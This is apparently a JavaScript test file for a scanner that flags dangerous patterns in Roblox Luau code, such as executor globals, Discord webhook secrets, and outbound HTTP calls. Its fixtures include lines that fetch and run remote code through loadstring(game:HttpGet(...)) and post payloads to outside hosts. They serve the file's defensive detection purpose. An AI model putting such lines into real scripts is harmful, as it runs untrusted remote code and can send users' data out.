"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const { inspectSourceSecurity } = require("../source-security");

test("blocks the dangerous pattern represented by the attached source", () => {
  const source = [
    "getgenv().targetId = 123",
    'local webhook = "https://discord.com/api/webhooks/1234567890/REDACTED"',
    'task.spawn(function() loadstring(game:HttpGet("https://pastefy.app/example/raw"))() end)',
    'task.spawn(function() loadstring(game:HttpGet("https://raw.githubusercontent.com/example/repo/main/x.lua"))() end)',
  ].join("\n");
  const findings = inspectSourceSecurity(source);
  const rules = new Set(findings.map((finding) => finding.rule));
  assert.ok(rules.has("executor-api"));
  assert.ok(rules.has("webhook-secret"));
  assert.ok(rules.has("dynamic-code"));
  assert.ok(rules.has("remote-http"));
  assert.ok(findings.every((finding) => finding.severity === "error"));
});

test("ignores dangerous-looking text inside line comments, long comments, and strings", () => {
  const source = [
    '-- loadstring(game:HttpGet("https://pastefy.app/x"))',
    "--[=[ getgenv(); loadstring(game:HttpGet('https://discord.com/api/webhooks/123/FAKE')) ]=]",
    'local help = "Do not call loadstring(game:HttpGet(url))"',
    'print("https://example.com/documentation")',
  ].join("\n");
  assert.deepEqual(inspectSourceSecurity(source), []);
});

test("blocks HTTP methods, executor globals, and remote numeric require calls", () => {
  const source = [
    "local env = getgenv()",
    'game:GetService("HttpService"):PostAsync("https://example.com", "payload")',
    "request({ Url = \"https://example.com\" })",
    "local module = require(123456789)",
  ].join("\n");
  const rules = new Set(inspectSourceSecurity(source).map((finding) => finding.rule));
  assert.ok(rules.has("executor-api"));
  assert.ok(rules.has("remote-http"));
  assert.ok(rules.has("remote-module"));
});

test("allows ordinary Luau and does not flag Kyperum-owned loader strings as user-source tokens", () => {
  const source = [
    'local Players = game:GetService("Players")',
    "local function greet(player)",
    '  print("Welcome, " .. player.Name)',
    "end",
    "for _, player in ipairs(Players:GetPlayers()) do greet(player) end",
    'local example = "loadstring(game:HttpGet(url))"',
  ].join("\n");
  assert.deepEqual(inspectSourceSecurity(source), []);
});
